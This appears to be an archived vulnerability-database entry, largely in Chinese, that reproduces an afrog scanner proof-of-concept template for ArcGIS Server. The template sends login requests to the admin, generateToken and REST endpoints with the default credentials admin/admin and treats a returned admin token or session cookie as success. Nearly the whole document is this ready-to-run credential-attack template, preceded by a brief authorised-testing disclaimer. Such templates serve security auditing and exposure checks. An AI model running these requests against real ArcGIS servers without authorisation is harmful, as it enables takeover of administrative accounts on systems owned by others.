---
title: 'arcgis-default-password: ArcGis Admin/Manager/Rest Default Password'
cve: ''
severity: 高危
type: ''
vendor: ''
product: ArcGIS Default Password
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/arcgis-default-password.yaml
biupoc_url: https://poc.biu.life/ti/5K8gozc8l4rpE9KIosfjcW74TMCcD_B1MAwo3suF5aZUYWaBypBzbtgHKSenU0PLKO2DSLNSFY8BfDmogQ8nEyGp3EZcmAnxRCbdQXsayiMojQ
references:
- https://community.esri.com/t5/arcgis-enterprise-questions/username-password-of-arcgis-server-manager-and-the/td-p/479277
- https://enterprise.arcgis.com/en/server/11.1/administer/windows/log-in-to-manager.htm
- https://esri.github.io/arcgis-cookbook/cookbooks/arcgis-enterprise/4.0.0.html
- https://supermarket.chef.io/cookbooks/arcgis-enterprise/versions/3.3.1
- https://enterprise.arcgis.com/en/server/11.4/administer/windows/editing-the-primary-site-administrator-account.htm
- https://enterprise.arcgis.com/en/portal/10.5/administer/linux/about-the-initial-administrator-account.htm
---

# arcgis-default-password: ArcGis Admin/Manager/Rest Default Password

> 数据来源：[BiuPoC](https://poc.biu.life/ti/5K8gozc8l4rpE9KIosfjcW74TMCcD_B1MAwo3suF5aZUYWaBypBzbtgHKSenU0PLKO2DSLNSFY8BfDmogQ8nEyGp3EZcmAnxRCbdQXsayiMojQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ArcGIS Default Password
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

ArcGIS admin default password admin / admin

## PoC

```yaml
id: arcgis-default-password

info:
  name: ArcGis Admin/Manager/Rest Default Password
  author: zan8in
  severity: high
  verified: true
  description: |-
    ArcGIS admin default password  admin / admin
  tags: arcgis,admin,defaultpassword
  created: 2023/06/24

rules:
  r0:
    request:
      method: POST
      path: /arcgis/admin/login?redirect=
      body: |
        password=50f9095ae55d9c0c64b218b961e477475b908c5718142f02a10feac18915f6bd062a7d1c7305649f23992bf1c2e71a6e84293c46afd9b2d57364f77ef14f6095&username=66ebb130d91c4614dc01ed00809fdb613910ffb770da1b2dc1661769348e2344f17df8b6c14cbca70bf5b843cf04fcc9b799bd000b44915b358f0498b666b4f3&encrypted=true
    expression: response.status == 302 && response.raw_header.bcontains(b"/arcgis/admin") && response.raw_header.bcontains(b"AGS_ADMIN_TOKEN")
    extractors:
      - type: word
        extractor:
          user: "admin"
          pass: "admin"
  r1:
    request:
      method: POST
      path: /arcgis/admin/generateToken
      body: |
        request=826841e7ba750ea698adb7ca058691a923b5530e08e2f9b81568b2ea858b8c2e8f14c632d6caae2a73cc113feed85069c4d7dcbaa9281c014304c8a7a55728dc&username=1d0bb95c735e50a26ef38ff8b5f7037b37cb59ef4058f2da9c0f449528225bacdf9186d8565862c962878c34d8afd87a3a99d5a095d540289a0b3d5d5c562620&password=6e8253afa39de6dadee3343b6e84005998b3f7421d5f519143945ef6a1f29d46c35f3fe7aa322a365f22a3cbb588412f2932a5a1a211b7373a3c987e990d17f3&expiration=4f69339bbeff68147fedbc07fa01a333c9a80556e4353e064c2672e30b1d0ba510a617463a28eb359390722d812e2143b6dc4e8cad6d3cd28e308f90539c6b76&referer=39ab8670c8f7b5fa4db0b81d8ae8444c8b856b2bc5ffddf982896e916f01f99ad3195c3dd81580565b67c27b788435d9fddd2d737c24fdcaa54f70b747fd06fe&client=08a2db040b42ede7b6f422bfaef67d207e4c6cb721c54baf32bd4cee6c3dd55511d7c3245190db4be648813b3f7fcea0ed976efe7e02ddb2ea11d4e5d4dc65a7&f=json&encrypted=true
    expression: response.status == 200 && response.body.bcontains(b'"token":') && response.body.bcontains(b'"expires":')
    extractors:
      - type: word
        extractor:
          user: "admin"
          pass: "admin"
  r2:
    request:
      method: POST
      path: /arcgis/rest/login
      body: |
        username=admin&password=35fbd03ddf1dfb560ccbeab750a3e2ae7be3537322f424160907157f2d8d1bdcacce094a43043e727a5edf732fbca9e041d8d0a87f088ba41a55ca88562342f6&redirect=&encrypted=true
    expression: response.status == 302 && response.raw_header.bcontains(b"/arcgis/rest/services") && response.raw_header.bcontains(b"agstoken=")
    extractors:
      - type: word
        extractor:
          user: "admin"
          pass: "admin"
expression: r0() || r1() || r2()
```

独立文件：[`pocs/2025/2025_arcgis-default-password-arcgis-admin-manager-rest-default-password.yaml`](../../pocs/2025/2025_arcgis-default-password-arcgis-admin-manager-rest-default-password.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/arcgis-default-password.yaml
- https://community.esri.com/t5/arcgis-enterprise-questions/username-password-of-arcgis-server-manager-and-the/td-p/479277
- https://enterprise.arcgis.com/en/server/11.1/administer/windows/log-in-to-manager.htm
- https://esri.github.io/arcgis-cookbook/cookbooks/arcgis-enterprise/4.0.0.html
- https://supermarket.chef.io/cookbooks/arcgis-enterprise/versions/3.3.1
- https://enterprise.arcgis.com/en/server/11.4/administer/windows/editing-the-primary-site-administrator-account.htm
- https://enterprise.arcgis.com/en/portal/10.5/administer/linux/about-the-initial-administrator-account.htm
